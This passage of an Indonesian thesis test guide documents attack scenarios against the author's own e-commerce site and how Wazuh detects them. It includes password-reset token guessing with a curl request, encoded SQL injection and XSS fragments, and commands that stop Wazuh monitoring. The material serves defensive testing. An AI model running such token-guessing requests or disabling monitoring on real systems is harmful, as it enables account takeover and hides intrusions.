**Mengapa menebak token praktis mustahil, dan mengapa tetap diuji.** Token dibuat dengan `crypto.randomBytes(32)`, yaitu **32 byte atau 64 karakter heksadesimal (256 bit)**. Jumlah kemungkinannya sekitar 10^77, sehingga tidak mungkin ditebak walau dicoba terus-menerus. Karena itu S10 **tidak menguji apakah token bisa ditebak** (jelas tidak), melainkan **apakah upaya menebaknya terdeteksi dan dihentikan**. Token yang tidak dikenal server hanya muncul kalau seseorang mengetik atau menebak token sendiri, karena tautan sah selalu berasal dari email. Tiga percobaan dari IP yang sama sudah cukup menjadi bukti niat jahat.

**Mengapa serangan ini tidak bisa diotomatiskan di sistem ini.** Di dunia nyata, penebakan token dilakukan dengan skrip (misalnya *Burp Intruder* atau `curl` berulang) ribuan kali. Pada aplikasi ini, **Turnstile diperiksa lebih dulu, sebelum token dicocokkan ke basis data** (lihat `reset-password/route.ts`). Akibatnya, skrip yang tidak memiliki token Turnstile ditolak **403** dan **tidak pernah sampai** ke tahap pencocokan token. Jadi mesin penebak otomatis berhenti di lapisan anti-bot; yang bisa menembus Turnstile hanyalah manusia yang menyelesaikan CAPTCHA satu per satu. Tiga percobaan manual itulah yang memicu deteksi. Fakta bahwa otomatisasi terhenti **bukan kelemahan, melainkan salah satu lapisan pertahanan** yang ditunjukkan pengujian ini.

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Token palsu via browser (CAPTCHA lolos) | Turnstile lolos, server mencari hash token, tidak ditemukan | **400**, event `user_password_reset_abuse` dengan `reason=unknown_token`, rule **111002** |
| Token palsu ke-3 dalam 15 menit | Korelasi 3 kejadian 111002 dari IP yang sama; aplikasi menghitung token palsu ke-3 dari perangkat yang sama | Rule **111003**, Telegram, Active Response, akses berikutnya **403**; perangkat dibatasi 30 menit (rule **111100**) |
| Token palsu via skrip (tanpa Turnstile) | Ditolak di lapisan anti-bot sebelum token dicek | **403** "Verifikasi anti-bot gagal"; tidak mencapai pencocokan token, jadi tidak menghasilkan 111002 |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Token palsu dimasukkan ke tautan reset untuk mengambil alih akun. Token hanya bisa dicocokkan aplikasi dengan token yang pernah diterbitkan | Route `reset-password`, `auth-tokens.ts`, Turnstile, Wazuh | Token acak 32 byte (256 bit, 64 karakter hex), berlaku 1 jam, sekali pakai; token tidak dikenal → rule **111002** level 8 per kejadian; reset berhasil mencabut semua sesi lama |
| 3 Jaringan | Tautan sah selalu berisi token dari server, jadi tiga token palsu dari IP yang sama pasti tebakan dan IP-nya ditahan | Active Response, Nginx `deny` | **3** kali dalam **900 detik** → rule **111003** level 12 → blokir **1800 detik** + Telegram |
| 7 Aplikasi (perangkat) | Formulir reset hanya bisa dikirim dari browser (Turnstile), jadi *cookie* perangkat penebak selalu ada. Tanpa ban perangkat, penebak cukup berganti VPN untuk mendapat jatah tebakan baru | `device-ban.ts`, *cookie* `sv_did` | Token palsu ke-3 dari perangkat yang sama dalam 15 menit → perangkat dibatasi **30 menit**; tanpa ban akun karena penebak tidak login dan token yang ditebak milik korban |

**Yang menutup akar masalah.**

| Lapisan | Tools | Parameter |
|---|---|---|
| Pencegahan | Token acak `crypto.randomBytes(32)` (64 karakter hex) disimpan sebagai hash; kedaluwarsa 1 jam; sekali pakai (atomik); semua sesi dicabut; tautan dari `APP_BASE_URL` (kebal *Host header poisoning*); Turnstile menahan otomatisasi; pembatas laju; pesan lupa password sama untuk semua email, sehingga email korban tidak pernah terungkap | Pembatas 5 permintaan per 10 menit per IP (lupa password dan reset dihitung bersama) |
| Deteksi | Token tidak dikenal → **111002**; 3 kali dalam 15 menit dari IP yang sama → **111003**; tautan kedaluwarsa/sudah dipakai → **111000**; banjir lupa password → **111001** | `frequency=3`, `timeframe=900`, `same_field ip_address` |
| Respons | **111003: blokir IP 30 menit + Telegram, disertai pembatasan perangkat 30 menit oleh aplikasi.** Tautan kedaluwarsa, tautan yang sudah dipakai, dan banjir permintaan hanya dicatat | Active Response timeout 1800; ban perangkat 30 menit |

**Persiapan.** Pakai **Firefox di Kali, VPN mati**, tanpa perlu login. Cek IP publik dengan `curl -s https://checkip.amazonaws.com` dari terminal, pastikan tidak sedang diblokir di IP Response, lalu isi IP itu di **Laporan Efektivitas**, pilih **S10**, dan tekan **Mulai**. Serangan ini memerankan penyerang yang **sudah mengetahui email korban**; untuk uji ini email korban tidak perlu nyata karena yang diuji adalah penebakan token, bukan pengiriman email.

**Langkah uji (varian inti, 10×): tebak token reset.** Jalankan dari **IP uji** (Kali), karena varian ini memblokir IP selama 30 menit.

1. Buat token tebakan 64 karakter hex: `openssl rand -hex 32`.
2. Buka `https://saladinshop.duckdns.org/reset-password?token=TOKEN_TEBAKAN`, isi password baru, selesaikan CAPTCHA, kirim. **Hasil:** **400** "Tautan reset kata sandi tidak valid atau telah digunakan sebelumnya." Alert **111002** (dicatat, belum ada Telegram).
3. Ulangi langkah 1–2 dengan **dua token tebakan lain** dalam 15 menit. **Hasil:** setelah token ke-3 muncul alert **111003**, Telegram, dan IP uji diblokir; perangkat ikut dibatasi 30 menit (Device & Account Ban, pemicu `password_reset_token_guessing`). Muat ulang toko: **403** dari Nginx.
4. Nyalakan VPN di Firefox yang sama, lalu buka toko. **Hasil:** **403** "Akses perangkat ini dibatasi sementara…" dari aplikasi, alert **111102**, Telegram, dan IP VPN ikut diblokir.
5. Buka toko dari **Chromium** melalui VPN lokasi lain. **Hasil:** situs terbuka, karena IP dan perangkatnya berbeda.
6. ADMIN: `grep -F 'reason=unknown_token' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 3 | cut -c1-230` dan `sudo tail -n 3 /var/ossec/logs/saladinshop-active-response.log`.
7. Tunggu blokir IP dan pembatasan perangkat berakhir sendiri (30 menit) sebelum ulangan berikutnya. Pembatas 5 permintaan per 10 menit per IP masih cukup untuk 3 percobaan.

**Bukti tambahan (1×): otomatisasi ditahan Turnstile.** Dari **VPN** (karena IP uji sedang diblokir), kirim tebakan token lewat skrip tanpa token Turnstile:

```bash
curl -i -H 'Content-Type: application/json' \
  -d "{\"token\":\"$(openssl rand -hex 32)\",\"new_password\":\"Serangan123!\"}" \
  https://saladinshop.duckdns.org/api/auth/reset-password
```

**Hasil:** **403** "Verifikasi anti-bot gagal. Muat ulang halaman." Permintaan ditolak di lapisan anti-bot **sebelum** token dicocokkan, sehingga skrip penebak tidak pernah mencapai basis data token dan tidak menghasilkan 111002. Ini membuktikan penebakan token tidak dapat diotomatiskan.

**Bukti tambahan (1×): banjir permintaan lupa password.** Kirim permintaan lupa password 7 kali berturut-turut. **Hasil:** permintaan ke-6 dan ke-7 dijawab **429**, alert **111001** tercatat (tanpa Telegram), dan respons untuk email terdaftar maupun tidak tetap sama, sehingga penyerang tidak bisa memakai fitur ini untuk memastikan email mana yang punya akun.

**Penjelasan untuk dosen.** "Reset password abuse adalah upaya mengambil alih akun orang lain lewat fitur lupa password. Penyerang biasanya sudah tahu email korban, lalu meminta reset atas nama korban dan mencoba menebak tokennya. Di sistem saya ada tiga lapis pertahanan. Pertama, token 256-bit, sekali pakai, berlaku satu jam, jadi mustahil ditebak. Kedua, Turnstile menahan skrip penebak otomatis sebelum sampai ke pengecekan token, jadi serangan tidak bisa dijalankan massal. Ketiga, tiga percobaan manual langsung memblokir IP itu 30 menit, membatasi perangkatnya 30 menit, dan mengirim Telegram ke saya. Pembatasan perangkat diperlukan karena formulir reset hanya bisa dikirim dari browser; tanpanya, penebak cukup berganti VPN untuk mendapat jatah tebakan baru. Email korban juga tidak pernah terungkap karena tautan dan pesan lupa password tidak menyebut email. Pelanggan yang membuka tautan lama hanya dicatat, tidak diblokir."

### SN — Pembelian Normal oleh Pelanggan (skenario normal)

**Apa dan kenapa perlu.** SN bukan serangan, dan **menggantikan kontrol normal per skenario**. Penguji berperan sebagai **pelanggan biasa** yang membeli satu produk dari awal sampai menerima email. Gunanya dua: (1) membuktikan sistem keamanan **tidak mengganggu pelanggan sah**, dan (2) menjadi dasar hitungan *false positive*. Kalau SN sampai memicu alert atau blokir, berarti rule terlalu sensitif.

**Hasil yang diharapkan secara keseluruhan:** pembelian selesai sampai email diterima, **tanpa** alert Wazuh, **tanpa** Telegram, **tanpa** blokir IP, dan **tanpa** ban perangkat atau akun.

**Persiapan (sekali sebelum ulangan pertama).**

1. **ADMIN:** pastikan produk uji punya stok (**Kelola Produk**) dan Midtrans masih mode **Sandbox** (kunci berawalan `SB-`; jangan tampilkan nilainya).
2. Siapkan **email uji** milik sendiri yang bisa dibuka di HP atau browser lain. Email inilah yang menerima data produk.
3. **PENGUJI:** pakai Chrome biasa, **tanpa VPN**, dari IP yang tidak sedang diblokir. Cek di dashboard **IP Response** dan **Device & Akun Ban**: IP dan perangkat penguji tidak ada di daftar aktif.
4. Di **Laporan Efektivitas** pilih skenario **SN**, isi IP publik penguji, lalu tekan **Mulai** tepat sebelum langkah 1.

**Langkah uji (satu ulangan).**

1. Catat jam mulai (UTC): `date -u` di terminal atau lihat jam laptop yang sudah disinkronkan.
2. **Pilih produk.** Buka `https://saladinshop.duckdns.org/` → **Katalog** → cari produk dengan kata kunci biasa (misalnya nama game) → buka halaman produk. **Hasil:** halaman tampil normal.
3. **Isi data checkout.** Tekan tombol **Beli**. Di halaman checkout, isi **Nama lengkap**, **Email** (email uji), dan **Nomor telepon**. Kolom voucher dikosongkan. Selesaikan centang **Turnstile**.
4. **Buat pesanan.** Tekan tombol bayar. **Hasil:** browser pindah ke halaman pembayaran **Midtrans Snap (Sandbox)**. Catat **kode pesanan** (tanpa `#`).
5. **Bayar.** Pilih metode, misalnya **Virtual Account**. Salin nomor VA, buka **simulator pembayaran Sandbox Midtrans** (`https://simulator.sandbox.midtrans.com`), pilih bank yang sama, tempel nomor VA, lalu bayar. Tidak ada uang sungguhan yang berpindah.
6. **Pemberitahuan pembayaran.** Tunggu beberapa detik. **ADMIN:** buka **Semua Pesanan** → pesanan tadi berstatus **lunas** dan produk **terkirim**; stok produk berkurang satu.
7. **Lihat hasil.** Browser kembali ke toko (otomatis atau lewat tombol kembali ke merchant) di halaman `/order/success/<kode>`. **Hasil:** tertulis **Pembayaran Berhasil** beserta data produk yang dibeli. Screenshot, lalu **sensor data akun produk**.
8. **Buka email.** Di kotak masuk email uji muncul email **"[SALADINSHOP] Pengiriman Akun Digital - Pesanan #<kode>"** berisi data produk. Cek juga folder **Spam**. Screenshot, sensor alamat email dan data akun.
9. **ADMIN: cek tidak ada efek samping** pada rentang waktu langkah 1–8:
   - **Security Events (Wazuh)** atau Wazuh Dashboard: tidak ada alert 110xxx dari IP penguji (khususnya **110900** webhook dan **110602** checkout).
   - Telegram: tidak ada pesan baru.
   - **IP Response** dan **Device & Akun Ban**: IP dan perangkat penguji tetap tidak ada.
10. Tekan **Selesai** di Laporan Efektivitas. Setelah 120 detik hasilnya **TN** (atau **FP** bila ada alert dari IP penguji). Catat juga kode pesanan dan jam email di lembar.

**Ulangan.** **10 kali** dengan Wazuh nyala (setiap ulangan pesanan baru), ditambah **1 kali** saat Wazuh mati (lihat [Wazuh Dimatikan](#wazuh-dimatikan-s01s10-dan-sn)).

**Lembar catat (untuk Tabel 4.17 dan 4.19 naskah).**

| Ulangan | Kode pesanan | Jam bayar (UTC) | Halaman Pembayaran Berhasil | Email diterima (jam) | Alert? | Blokir/ban? |
|---|---|---|---|---|---|---|
| 1 | | | Ya/Tidak | | Tidak/Ya (rule) | Tidak/Ya |
| … | | | | | | |
| 10 | | | | | | |

Hitung: pembelian berhasil x/10, email diterima x/10, FP (ulangan yang ada alert) x/10, terkena blokir x/10, dan median selisih jam bayar → email diterima.

**Penjelasan untuk dosen.** "SN adalah pelanggan biasa yang membeli produk sampai menerima email. Saya ulang 10 kali. Hasilnya tidak ada alert, tidak ada blokir, dan pembeliannya selesai semua. Ini membuktikan rule saya hanya bereaksi pada jejak teknis serangan, misalnya pola SQL, skrip, atau tanda tangan webhook yang salah, dan tidak mengganggu pembeli sungguhan. Data SN juga saya pakai untuk menghitung *false positive rate*."

---

### Wazuh Dimatikan (S01–S10)

**Apa dan kenapa perlu.** Bagian ini menjawab pertanyaan dosen: *kalau Wazuh mati, apa yang dialami penyerang dan apa yang terjadi pada tampilan web?* Semua skenario **serangan** (S01–S10) dijalankan lagi **1 kali** saat Wazuh **mati**. **SN tidak diuji** di kondisi ini: SN memang tidak memicu alert, blokir, maupun Telegram saat Wazuh nyala, jadi mematikan Wazuh tidak mengubah apa pun bagi pembeli; SN cukup dipakai untuk menghitung *false positive* pada kondisi nyala. Hasil "Wazuh nyala" tidak perlu diuji ulang, karena sudah ada dari pengujian utama. Pencegahan di aplikasi **tetap menyala**, jadi yang dibandingkan murni **peran Wazuh**: deteksi, blokir otomatis, notifikasi, dan jejak audit. Pengujian ini **tidak dicatat di Laporan Efektivitas**; buktinya berupa screenshot layar penyerang dan tampilan web.

**Penting.** Mematikan Wazuh berarti pemantauan mati sementara. Kerjakan bagian ini **setelah** semua pengujian Wazuh nyala selesai, dalam satu jendela uji, lalu **nyalakan kembali** begitu selesai.

**Yang diharapkan (jujur, sesuai cara kerja sistem).**

| Skenario | Saat Wazuh nyala (dari uji utama) | Saat Wazuh mati |
|---|---|---|
| S01 SQLi, S08 XSS | Payload ditolak **400**, lalu IP diblokir: seluruh situs jadi **403** bagi penyerang selama 30 menit; perangkat dibatasi; Telegram masuk | Tetap **ditolak 400** dan data tidak bocor. Perangkat **tetap dibatasi aplikasi** (browser yang sama dapat 403 dari *middleware*), tetapi IP **tidak diblokir**: dari browser lain di IP yang sama halaman toko **tetap terbuka (200)** dan penyerang bisa mengulang terus; tidak ada alert maupun Telegram |
| S02 defacement | Halaman berubah, tetapi terdeteksi beserta akun pelakunya dan Telegram masuk | Halaman toko **berubah dan terus tampil** ke pengunjung tanpa ada yang tahu |
| S03, S04 login skrip | Login ditolak, lalu IP diblokir (403); Telegram masuk | Tetap ditolak aplikasi (Turnstile, kunci login 15 menit), tetapi situs tetap terbuka dan penyerang bisa terus mencoba |
| S05 BOLA | **404**, lalu IP diblokir (403); perangkat dan akun dibatasi; Telegram masuk | Tetap **404**; perangkat dan akun tetap dibatasi aplikasi, tetapi IP tidak diblokir, jadi dari browser dan akun lain penyerang bisa terus menebak kode pesanan |
| S06, S07 checkout | Pesanan bot dan diskon palsu ditolak, lalu IP diblokir (403); pada S07 perangkat dan akun dibatasi; Telegram masuk | Tetap ditolak aplikasi (pada S07 perangkat dan akun tetap dibatasi), tetapi IP tidak diblokir, jadi bot atau browser lain bisa terus mengirim permintaan |
| S09 webhook palsu | **403**, status pesanan tidak berubah, lalu IP diblokir; Telegram masuk | Tetap **403** dan status pesanan tidak berubah, tanpa blokir maupun Telegram |
| S10 reset password | Token palsu ditolak, lalu IP diblokir (403); perangkat dibatasi; Telegram masuk | Token palsu tetap ditolak dan perangkat tetap dibatasi aplikasi pada token ke-3, tetapi IP tidak diblokir dan tidak ada Telegram, jadi browser lain bisa terus menebak |

**Langkah.**

1. **ADMIN: matikan Wazuh.** Catat jamnya (`date -u`).

   ```bash
   # di EC2 App
   sudo systemctl stop wazuh-agent
   # di EC2 Wazuh
   sudo systemctl stop wazuh-manager
   ```

   Cek keduanya `inactive (dead)` dengan `sudo systemctl status wazuh-agent` dan `sudo systemctl status wazuh-manager`. Aplikasi, Nginx, dan n8n **tetap jalan**.
2. Pastikan IP uji **tidak** sedang diblokir dan file S02 dalam keadaan asli.
3. Untuk **setiap** skenario S01–S10 (untuk skenario yang membatasi perangkat, buka halaman toko dari **browser lain** di IP yang sama untuk menunjukkan situs masih terbuka):
   - Jalankan **langkah uji yang sama** seperti di bagian skenario tersebut (satu kali saja). **Tidak perlu** menekan Mulai/Selesai di Laporan Efektivitas.
   - Catat jamnya dan hasilnya di lembar (kolom "Hasil teramati saat nonaktif" pada Tabel 4.19 naskah).
   - Screenshot **layar penyerang** dan **tampilan web**: respons yang diterima, lalu buka halaman toko dari IP yang sama untuk menunjukkan situs **masih terbuka** (bukan 403). Contoh untuk S01: `python3 uji-sqli.py`, lalu `curl -s -o /dev/null -w "%{http_code}\n" https://saladinshop.duckdns.org/` → semua payload **400**, halaman toko tetap **200**.
4. **S02 wajib dipulihkan sebelum Wazuh dinyalakan** (sebagai `ubuntu`, pakai perintah pemulihan di S02). Kalau file masih berubah saat agent menyala, FIM bisa melaporkannya belakangan dan datanya tercampur.
5. **ADMIN: bukti kosong.** Screenshot pada rentang waktu langkah 3: **Wazuh Dashboard** (*Threat Hunting*) **tidak ada** alert baru, **Telegram** tidak ada pesan baru, dan **IP Response** tidak ada blokir baru. **Jangan pakai halaman Security Events dasbor sebagai bukti kosong**: halaman itu membaca catatan aplikasi sendiri (kolom "Rule Wazuh\*" hanya pemetaan dari aplikasi), jadi kejadiannya **tetap muncul** walau Wazuh mati. Justru itu bukti bahwa kejadian hanya tersimpan di log aplikasi tanpa ada yang menindaklanjuti.
6. **ADMIN: nyalakan kembali.** Catat jamnya.

   ```bash
   # di EC2 Wazuh (manager dulu)
   sudo systemctl start wazuh-manager
   # di EC2 App
   sudo systemctl start wazuh-agent
   ```

   Tunggu 1–2 menit, lalu pastikan agent **Active** di Wazuh Dashboard atau dengan `sudo /var/ossec/bin/agent_control -l` di EC2 Wazuh.
7. Pilih screenshot untuk Gambar 4.64: (a) layar penyerang S01 saat Wazuh mati (400, toko tetap 200) disandingkan dengan halaman 403 saat Wazuh nyala; (b) halaman S02 yang berubah; (c) dashboard dan Telegram yang kosong. Hasil per skenario diisi ke Tabel 4.19 naskah.

**Catatan jujur untuk pembahasan.** Ban **perangkat** dan **akun**, kunci login 15 menit, dan Turnstile dilakukan aplikasi, bukan Wazuh, jadi tetap berjalan saat Wazuh mati. Yang benar-benar hilang adalah **alert, blokir IP, Telegram, dan deteksi perubahan file (S02)**.

**Penjelasan untuk dosen.** "Waktu Wazuh saya matikan, serangan S01 sampai S10 tetap gagal menembus aplikasi, karena yang menahan memang aplikasi: Prisma memakai query terparameter, React menyandikan output, Turnstile menahan bot, pesanan dicek pemiliknya, dan webhook dicek tanda tangannya. Bedanya, tidak ada yang tahu ada serangan. Tidak ada alert, IP penyerang tidak diblokir, dan tidak ada Telegram, jadi penyerang bisa terus mencoba. Untuk defacement, perubahan file lewat SSH tetap berhasil, dan saat Wazuh mati tidak ada yang mengetahuinya. Pembeli normal tetap lancar di kedua kondisi. Jadi Wazuh berperan mendeteksi, mengurung, dan memberi tahu, bukan menggantikan pertahanan aplikasi."


### Pengukuran CPU dan RAM (Tabel 4.23 naskah)

**Apa dan kenapa perlu.** Tabel 4.23 naskah memuat rata-rata CPU dan RAM kedua EC2 pada tiga kondisi: **diam**, **lalu lintas normal**, dan **pengujian**. Ini menjawab pertanyaan "seberapa berat sistem keamanan ini bagi server". Sesuai Tabel 3.4 naskah, datanya diambil dengan `vmstat` (CPU) dan `/proc/meminfo` (RAM).

**Cara hitung.**

- **CPU (%)** = 100 − kolom `id` (idle) pada `vmstat`, dirata-rata tiap 5 detik selama 5 menit.
- **RAM (MiB)** = `MemTotal − MemAvailable` dari `/proc/meminfo`, dirata-rata dengan cara yang sama. `MemAvailable` dipakai (bukan `free`) karena cache Linux bisa dilepas kapan saja, jadi tidak dihitung sebagai terpakai.

**Persiapan (sekali, di EC2 App dan EC2 Wazuh).** Simpan skrip ini di kedua server:

```bash
cat > ~/ukur-sumber-daya.sh <<'EOF'
#!/usr/bin/env bash
# Pakai: bash ~/ukur-sumber-daya.sh <kondisi> [detik]   contoh: bash ~/ukur-sumber-daya.sh diam
LABEL=${1:-uji}; DUR=${2:-300}; N=$((DUR/5))
echo "[$LABEL] $(hostname) mulai   $(date -u +%FT%TZ)"
vmstat -n 5 $((N+1)) | awk 'NR>3 {cpu+=100-$15; n++} END {printf "CPU rata-rata : %.1f %%\n", cpu/n}' &
for i in $(seq "$N"); do
  awk '/^MemTotal/{t=$2} /^MemAvailable/{a=$2} END{print (t-a)/1024}' /proc/meminfo
  sleep 5
done | awk '{s+=$1; n++} END {printf "RAM rata-rata : %.0f MiB\n", s/n}'
wait
echo "[$LABEL] $(hostname) selesai $(date -u +%FT%TZ)"
EOF
chmod +x ~/ukur-sumber-daya.sh
```

Skrip berjalan **5 menit** (60 sampel) lalu mencetak rata-rata CPU dan RAM. Jalankan **bersamaan di kedua EC2** (dua jendela SSH) supaya rentang waktunya sama.

**Tiga kondisi pengukuran.**

| Kondisi | Yang dilakukan selama 5 menit | Perintah di kedua EC2 |
|---|---|---|
| **Diam** | Wazuh **nyala**, tidak ada pengujian dan tidak ada yang membuka toko. Pastikan tidak ada blokir aktif | `bash ~/ukur-sumber-daya.sh diam` |
| **Lalu lintas normal** | Satu kali **SN** penuh (buka katalog, *checkout*, bayar di simulator Sandbox, buka email), lalu terus membuka beberapa halaman toko sampai 5 menit habis | `bash ~/ukur-sumber-daya.sh normal` |
| **Pengujian** | Satu skenario serangan yang paling banyak permintaannya, misalnya **S03** (skrip login) disusul **S01**, sampai deteksi, blokir, dan Telegram selesai | `bash ~/ukur-sumber-daya.sh pengujian` |

**Catat untuk tiap kondisi:** CPU rata-rata, RAM rata-rata, jam mulai dan selesai (UTC), serta nama server. Screenshot keluaran terminal kedua EC2 sebagai bukti (IP Tailscale di *prompt* disensor). Ulangi tiap kondisi **3 kali** bila ingin hasil lebih stabil, lalu ambil rata-ratanya.

**Yang perlu diingat saat membaca hasil.**

- EC2 App bertipe **t3.micro (1 GiB RAM)**, sedangkan EC2 Wazuh bertipe **t3.medium (4 GiB RAM)**. Wazuh Indexer (OpenSearch) memang memakai RAM besar sejak diam, jadi RAM Wazuh yang tinggi pada kondisi diam itu wajar, bukan akibat serangan.
- Instans **t3** memakai *CPU credit*. Kalau CPU lama di atas *baseline* (t3.micro 10 %, t3.medium 20 %), kreditnya terpakai. Sebutkan di pembahasan bila nilai pengujian melewati *baseline*.
- Sebagai pembanding opsional, grafik **CPUUtilization** di CloudWatch (EC2 → instans → *Monitoring*) dapat dicocokkan dengan rentang waktu yang sama. RAM tidak tersedia di CloudWatch tanpa CloudWatch Agent, jadi angka RAM tetap dari skrip.

**Penjelasan untuk dosen.** "Saya mengukur CPU dan RAM kedua server pada tiga kondisi, masing-masing 5 menit dengan sampel tiap 5 detik, memakai `vmstat` dan `/proc/meminfo`. Kondisi diam menunjukkan beban dasar sistem, lalu lintas normal menunjukkan beban saat pelanggan berbelanja, dan pengujian menunjukkan beban saat serangan dideteksi dan diblokir. Selisih antara kondisi diam dan pengujian adalah beban tambahan dari sistem keamanan."

---

## Bagian 5 — Ringkasan 10 skenario + 2 pembanding

| ID | Skenario | Varian inti (10× saat Wazuh nyala) | Rule | Respons |
|---|---|---|---|---|
| S01 | SQL injection | Payload SQL di pencarian atau URL | 110100 | **Blokir** IP + ban perangkat |
| S02 | Web defacement (penyerang sudah punya akses server) | V1 Nginx → halaman judi online; V2 kunci Midtrans di `.env` diganti | 110200 / 110201 / 110202 (whodata) | Notifikasi + pemulihan + cabut akses, **tanpa blokir IP** |
| S03 | Brute force | Login skrip tanpa Turnstile ke 1 akun (file kamus password) | 110306 / 110307 | **Blokir** IP + Telegram |
| S04 | Credential stuffing | Daftar kredensial (email berbeda) dari skrip | 110402 | **Blokir** IP + Telegram |
| S05 | BOLA | Akun B membuka pesanan akun A | 110500 / 110501 | **Blokir** IP + ban perangkat dan akun |
| S06 | Fake order oleh bot | 3 checkout tanpa token Turnstile dalam 5 menit | 110602 → 110603 | **Blokir** IP + Telegram |
| S07 | Voucher abuse (manipulasi diskon) | Kolom diskon diubah sampai 100% | 110702 | **Blokir** IP + Telegram + ban perangkat dan akun |
| S08 | XSS | `<script>` di URL halaman | 110800 | **Blokir** IP + ban perangkat |
| S09 | Webhook palsu | Tanda tangan palsu (penyerang tidak tahu server key) | 110900 | **Blokir** IP + Telegram (IP Midtrans dikecualikan) |
| S10 | Reset password abuse | 3 token reset palsu dalam 15 menit | 111002 → 111003 | **Blokir** IP + Telegram |
| SN | Pembelian normal (pengganti kontrol normal) | Checkout → bayar Midtrans Sandbox → halaman Pembayaran Berhasil → email data produk | Tidak boleh ada | Tidak ada alert, blokir, maupun ban |
| Mati | Wazuh dimatikan (pembanding) | S01–S10 masing-masing 1× saat Wazuh mati, tidak dicatat di laporan | Tidak ada (Wazuh mati) | Serangan tetap ditolak aplikasi tetapi tanpa deteksi, blokir, dan Telegram; S02 berhasil tanpa diketahui |

**Dasar kebijakan respons bertingkat:** serangan yang butuh keahlian dan alat peretasan (dikenali dari jejak teknisnya) diblokir dan dilaporkan, perilaku yang juga bisa dilakukan pelanggan biasa hanya dibatasi dan dicatat, dan perubahan file di server (S02) dilaporkan lalu dipulihkan karena blokir IP tidak menghentikannya.

---

## Bagian 6 — Temuan dan perbaikan selama pengujian (untuk pembahasan)

| No | Temuan | Skenario | Perbaikan |
|---|---|---|---|
| 1 | Penyerang ganti IP dengan VPN dan kembali mengakses setelah diblokir | Lintas skenario | Ban sementara berbasis cookie perangkat bertanda tangan dan akun |
| 2 | Event dari middleware tidak tercatat: relay memakai `http://`, lalu redirect 301 mengubah POST menjadi GET | S01, S08 | Relay internal ke `127.0.0.1:3000` |
| 3 | Payload yang di-encode browser (`%3Cscript%3E`, `%27%20OR`) tidak terdeteksi | S01, S08 | Query di-decode bertahap sebelum dicocokkan |
| 4 | Credential stuffing lolos bila rangkaian melewati batas jendela tetap 10 menit | S04 | Jendela geser (*sliding window*) |
| 5 | Unblock dari dashboard gagal (Wazuh error 1652) setelah timeout diubah | Respons | n8n memanggil script langsung (`!saladinshop-ip-control.py`) |
| 6 | Blokir baru diabaikan (`duplicate_ignored`) setelah unblock manual saat timer lama masih berjalan | Respons | Belum diperbaiki, prosedur uji menunggu auto-expire |
| 7 | Dua checkout paralel dapat memakai voucher sekali-pakai dua kali | S07 | Kunci transaksi per voucher+akun |
| 8 | Penolakan voucher dan manipulasi harga tidak meninggalkan jejak di Wazuh | S07 | Dicatat sebagai `voucher_abuse_attempt` / `checkout_tampering_attempt` |
| 9 | Tanda tangan webhook bisa dipalsukan bila server key kosong | S09 | Ditolak bila kunci kosong; perbandingan timing-safe |
| 10 | Lupa password menjawab lebih lambat untuk email terdaftar | S10 | Waktu respons minimum yang sama |
| 11 | Halaman Daftar (409 "Email sudah terdaftar") dan Kirim Ulang Verifikasi (tiga pesan berbeda) membocorkan keberadaan akun | S10 | Respons dan waktu disamakan di ketiga pintu; pemilik akun diberi tahu lewat email |
| 12 | FIM memantau folder source secara realtime, sehingga setiap deploy sah memicu alert defacement (false positive) | S02 | Cakupan FIM dipersempit ke file yang tidak seharusnya berubah |

---

## Lampiran A — Perubahan file tanpa izin (FIM)

Isi lampiran ini sudah dipindahkan ke **S02 — Web Defacement** di Bagian 4.

---

## Lampiran B — Cara menyiapkan pembanding untuk perubahan IP

Untuk presentasi, bedakan pertanyaan yang ingin dijawab. V1 (blokir IP) memeriksa apakah IP yang sudah diblokir ditolak. V2 (blokir IP ditambah profil/akun) memeriksa apakah aplikasi juga menolak profil browser atau akun yang sudah memiliki penalti aktif.

Gunakan dua jenis bukti. Pertama, bandingkan cookie pada kunjungan normal ketika kondisi awal bersih. Kedua, pakai log eksperimen terdahulu atau lingkungan uji terkendali dengan penalti profil uji yang sudah disiapkan. Ikuti Lampiran C untuk Chrome dan Lampiran D untuk pencocokan bukti. Pada skenario yang hanya membatasi IP atau memberi alert, penalti profil bisa tidak ada. Catat lapis kontrol yang memang berlaku.

---

## Lampiran C — Memeriksa cookie di browser (untuk demo dan penjelasan)

**Tujuan:** menunjukkan bahwa situs memberi profil browser ID sendiri. Ada tiga hal yang sering tertukar. **IP** adalah alamat jaringan yang dilihat server. **`sv_did`** adalah cookie identitas profil yang dibuat SALADINSHOP. **Cookie sesi** dipakai aplikasi untuk mengenali akun yang sedang login. Nama “Device” pada dashboard merujuk ke profil browser yang membawa cookie tersebut. Browser di komputer yang sama bisa punya penyimpanan cookie berbeda.

### C.1 Menemukan cookie `sv_did` di Chrome pada Windows

1. Buka Chrome dengan profil uji, lalu buka halaman utama situs penelitian lewat HTTPS. Cukup kunjungan normal, tanpa login.
2. Tekan **F12** atau **Ctrl+Shift+I**. Panel DevTools akan muncul di samping atau di bawah halaman.
3. Buka tab **Application**. Kalau belum kelihatan, klik **»** di deretan tab untuk melihat tab lain.
4. Di panel kiri, pada bagian **Storage**, buka **Cookies**, lalu pilih domain situs yang baru dibuka.
5. Di tabel sebelah kanan, cari baris yang kolom **Name**-nya **`sv_did`**. Klik baris itu jika perlu melihat nilainya untuk perbandingan lokal.
6. Ambil screenshot nama dan atribut cookie. **Sensor seluruh kolom Value dan panel Cookie Value** sebelum dimasukkan ke laporan. Jika ada baris cookie sesi, sensor nilainya juga.

Jalur singkatnya **Chrome → F12 → Application → Storage → Cookies → pilih domain → cari `sv_did`**. [Dokumentasi Chrome DevTools — Cookies](https://developer.chrome.com/docs/devtools/application/cookies/)

| Yang terlihat | Yang dijelaskan ke dosen |
|---|---|
| **Name = `sv_did`** | Ini nama cookie yang dibuat aplikasi untuk profil browser. |
| **Value** | Bentuknya `UUID.tanda_tangan`. UUID sebelum titik adalah ID acak. HMAC-SHA256 setelah titik memungkinkan server memeriksa keaslian ID. Pakai label lokal seperti A dan B saat mengajar atau membuat screenshot. |
| **HttpOnly** | Browser membatasi akses JavaScript ke cookie ini. DevTools tetap bisa memperlihatkannya kepada operator browser. JavaScript biasa tidak dapat membacanya lewat `document.cookie`. |
| **Secure** | Saat HTTPS dikenali oleh konfigurasi proxy/aplikasi, atribut ini membatasi pengiriman cookie ke koneksi aman. |
